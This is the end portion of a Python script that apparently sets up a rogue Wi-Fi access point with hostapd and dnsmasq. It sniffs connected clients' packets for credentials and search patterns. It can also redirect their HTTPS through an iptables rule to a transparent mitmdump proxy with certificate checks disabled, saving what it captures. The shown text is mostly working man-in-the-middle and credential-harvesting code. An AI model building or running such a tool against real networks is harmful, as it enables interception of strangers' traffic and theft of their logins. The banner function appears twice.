        # SMB (445): file transfer; without decryption we only detect traffic
        # RTSP (554): stream; without RTP reassembly we don't extract file
        # SSH (22): encrypted, cannot extract file content

        # Search for patterns and credentials in the whole payload (both directions)
        if payload:
            source_url = ""
            if (dport in (80, 8080) or sport in (80, 8080)) and is_from_client:
                key = (ip_layer.dst, dport, ip_layer.src, sport)
                buf = stream_buffers.get(key, b"")
                if buf:
                    source_url = extract_http_request_url(buf) or ""
            scan_payload_for_patterns(payload, client_dir_path, search_patterns, source_url=source_url)

    def handle_pkt(pkt):
        if stop_event.is_set():
            return
        if not pkt.haslayer(Ether):
            return
        client_mac = get_client_mac(pkt)
        if not client_mac:
            return
        if pkt.haslayer(Raw):
            payload = bytes(pkt[Raw].load)
            is_from_client = pkt.src.lower() == client_mac
            process_tcp_payload(pkt, payload, is_from_client)

    while not stop_event.is_set():
        try:
            sniff(
                iface=device,
                prn=handle_pkt,
                stop_filter=lambda x: stop_event.is_set(),
                store=False,
                timeout=3,
            )
        except Exception as e:
            if stop_event.is_set():
                break
            logging.warning("Sniffer error (retrying in 5s): %s", e)
            time.sleep(5)


def _print_banner() -> None:
    """Print ASCII banner to stdout (with color if available)."""
    try:
        if HAS_COLORAMA:
            print(f"{Fore.CYAN}{Style.BRIGHT}{BANNER}{R}")
        else:
            print(BANNER)
    except Exception:
        print(BANNER)


def _print_banner() -> None:
    """Print ASCII banner to stdout (with color if available)."""
    try:
        if HAS_COLORAMA:
            print(f"{Fore.CYAN}{Style.BRIGHT}{BANNER}{R}")
        else:
            print(BANNER)
    except Exception:
        print(BANNER)


def main() -> int:
    _print_banner()
    # Check root/sudo on startup (before anything else)
    if not check_root():
        return 1

    args = parse_args()
    setup_logging(args.verbose)

    # Check dependencies
    ok, missing_bin, missing_mod = check_dependencies()
    if not ok:
        if missing_bin:
            logging.error(
                "Missing system binaries: %s. Install with:\n  sudo apt install hostapd dnsmasq iptables iproute2",
                ", ".join(missing_bin),
            )
        if missing_mod:
            logging.error("Missing Python modules: %s", ", ".join(missing_mod))
        print(
            f"\n{Fore.YELLOW}{Style.BRIGHT}Install dependencies? (Python: pip; system: apt) [y/N]:{R} ",
            end="",
            flush=True,
        )
        try:
            resp = input().strip().lower()
        except (EOFError, KeyboardInterrupt):
            resp = "n"
        if resp in ("y", "yes", "s", "si", "sí"):
            if missing_mod:
                logging.info("Installing Python dependencies...")
                if not install_python_deps():
                    logging.error("Could not install Python modules.")
                    return 1
                logging.info("Python modules installed.")
            if missing_bin:
                logging.info("Installing system binaries (apt)...")
                r = subprocess.run(
                    ["apt", "install", "-y", "hostapd", "dnsmasq", "iptables", "iproute2"],
                    capture_output=True,
                    text=True,
                )
                if r.returncode != 0:
                    logging.error(
                        "Could not install binaries. Run manually:\n  sudo apt install hostapd dnsmasq iptables iproute2"
                    )
                    return 1
                logging.info("System binaries installed.")
            # Re-check
            ok2, missing_bin2, missing_mod2 = check_dependencies()
            if not ok2:
                logging.error("Still missing: binaries %s, modules %s", missing_bin2, missing_mod2)
                return 1
        else:
            logging.error("Install dependencies and run the script again.")
            return 1

    ap_mac = get_interface_mac(args.device)
    if not ap_mac:
        logging.error("Could not get MAC for %s", args.device)
        return 1

    CAPTURES_DIR.mkdir(parents=True, exist_ok=True)
    tmp_dir = tempfile.mkdtemp()
    hostapd_cfg = os.path.join(tmp_dir, "hostapd.conf")
    build_hostapd_config(
        args.device,
        args.name,
        args.password,
        args.encryption,
        hostapd_cfg,
    )

    hostapd_proc = None
    dnsmasq_proc = None
    mitmproxy_proc: subprocess.Popen | None = None
    cleanup_cmds: list[str] = []
    stop_event = threading.Event()
    sniffer_thread: threading.Thread | None = None
    mitm_watcher_thread: threading.Thread | None = None
    cleanup_done = False

    def _kill_proc(proc: subprocess.Popen | None, name: str, timeout: float = 2.0) -> None:
        if proc is None:
            return
        if proc.poll() is not None:
            return
        try:
            proc.terminate()
            proc.wait(timeout=timeout)
        except subprocess.TimeoutExpired:
            try:
                proc.kill()
                proc.wait(timeout=1)
            except Exception:
                pass
        except Exception:
            pass

    def cleanup():
        nonlocal cleanup_done
        if cleanup_done:
            return
        cleanup_done = True
        stop_event.set()
        if sniffer_thread and sniffer_thread.is_alive():
            sniffer_thread.join(timeout=3)
        if mitm_watcher_thread and mitm_watcher_thread.is_alive():
            mitm_watcher_thread.join(timeout=2)
        for cmd in cleanup_cmds:
            try:
                subprocess.run(cmd, shell=True, capture_output=True)
            except Exception:
                pass
        _kill_proc(mitmproxy_proc, "mitmdump", timeout=3)
        _kill_proc(dnsmasq_proc, "dnsmasq", timeout=2)
        _kill_proc(hostapd_proc, "hostapd", timeout=2)
        subprocess.run(["pkill", "-9", "-f", "mitmdump --mode transparent"], capture_output=True, timeout=1)
        subprocess.run(["pkill", "-9", "-f", "dnsmasq -C /tmp/"], capture_output=True, timeout=1)
        subprocess.run(["pkill", "-9", "-f", r"hostapd\s+"], capture_output=True, timeout=1)
        try:
            shutil.rmtree(tmp_dir, ignore_errors=True)
        except Exception:
            pass
        logging.info("AP and captures closed successfully.")

    def sig_handler(signum, frame):
        logging.info("Signal received (Ctrl+C). Shutting down...")
        cleanup()
        sys.exit(0)

    signal.signal(signal.SIGINT, sig_handler)
    signal.signal(signal.SIGTERM, sig_handler)

    try:
        hostapd_proc, dnsmasq_proc, cleanup_cmds = start_ap(
            args.device, args.internet, hostapd_cfg
        )
    except Exception as e:
        logging.exception("Error starting AP: %s", e)
        cleanup()
        return 1

    logging.info("AP started: SSID=%s, interface=%s, internet=%s", args.name, args.device, args.internet)

    # Optional SSL interception (transparent mitmproxy). 8443 to avoid clash with serve_test_capture.py (8080)
    MITM_PORT = 8443
    if getattr(args, "ssl_intercept", False):
        if shutil.which("mitmdump") is None:
            logging.warning("mitmdump not found. Install with: pip install mitmproxy (or apt install mitmproxy). HTTPS will not be redirected.")
        else:
            try:
                with open("/proc/sys/net/ipv4/conf/all/send_redirects") as f:
                    old_redirects = f.read().strip()
                with open("/proc/sys/net/ipv4/conf/all/send_redirects", "w") as f:
                    f.write("0")
                cleanup_cmds.append(f"echo {old_redirects} > /proc/sys/net/ipv4/conf/all/send_redirects")
                subprocess.run(
                    [
                        "iptables", "-t", "nat", "-A", "PREROUTING",
                        "-i", args.device, "-p", "tcp", "--dport", "443",
                        "-j", "REDIRECT", "--to-port", str(MITM_PORT),
                    ],
                    check=True,
                )
                cleanup_cmds.append(
                    f"iptables -t nat -D PREROUTING -i {args.device} -p tcp --dport 443 -j REDIRECT --to-port {MITM_PORT}"
                )
                mitm_confdir = os.path.join(tmp_dir, "mitmproxy")
                os.makedirs(mitm_confdir, mode=0o700, exist_ok=True)
                addon_path = Path(__file__).resolve().parent / "mitm_addon.py"
                captures_abs = str(CAPTURES_DIR.resolve())
                mitm_env = {**os.environ, "HOME": tmp_dir, "CAPTURES_DIR": captures_abs}
                mitm_cmd = [
                    "mitmdump", "--mode", "transparent", "-p", str(MITM_PORT),
                    "--set", "ssl_insecure=true",
                    "--set", f"confdir={mitm_confdir}",
                ]
                if addon_path.exists():
                    mitm_cmd.extend(["-s", str(addon_path)])
                mitmproxy_proc = subprocess.Popen(
                    mitm_cmd,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.PIPE,
                    env=mitm_env,
                )
                time.sleep(1.5)
                if mitmproxy_proc.poll() is not None:
                    err_b = mitmproxy_proc.stderr and mitmproxy_proc.stderr.read()
                    err = (err_b or b"").decode("utf-8", errors="replace").strip()
                    if not err:
                        err = "no message (check ~/.mitmproxy or permissions)."
                    if "address already in use" in err or "Errno 98" in err:
                        err = f"{err} (try another port or free {MITM_PORT})."
                    logging.warning("mitmdump did not start: %s", err)
                    mitmproxy_proc = None
                else:
                    logging.info("SSL interception active (mitmdump port %s).", MITM_PORT)
            except Exception as e:
                logging.warning("Could not enable SSL interception: %s", e)

    sniffer_thread = threading.Thread(
        target=run_sniffer,
        args=(args.device, ap_mac, args.search_patterns, stop_event),
        daemon=True,
    )
    sniffer_thread.start()

    mitm_watcher_thread = threading.Thread(
        target=run_mitm_leak_watcher,
        args=(CAPTURES_DIR, stop_event),
        daemon=True,
    )
    mitm_watcher_thread.start()

    try:
        sniffer_thread.join()
    except KeyboardInterrupt:
        pass
    finally:
        cleanup()

    return 0


if __name__ == "__main__":
    sys.exit(main())
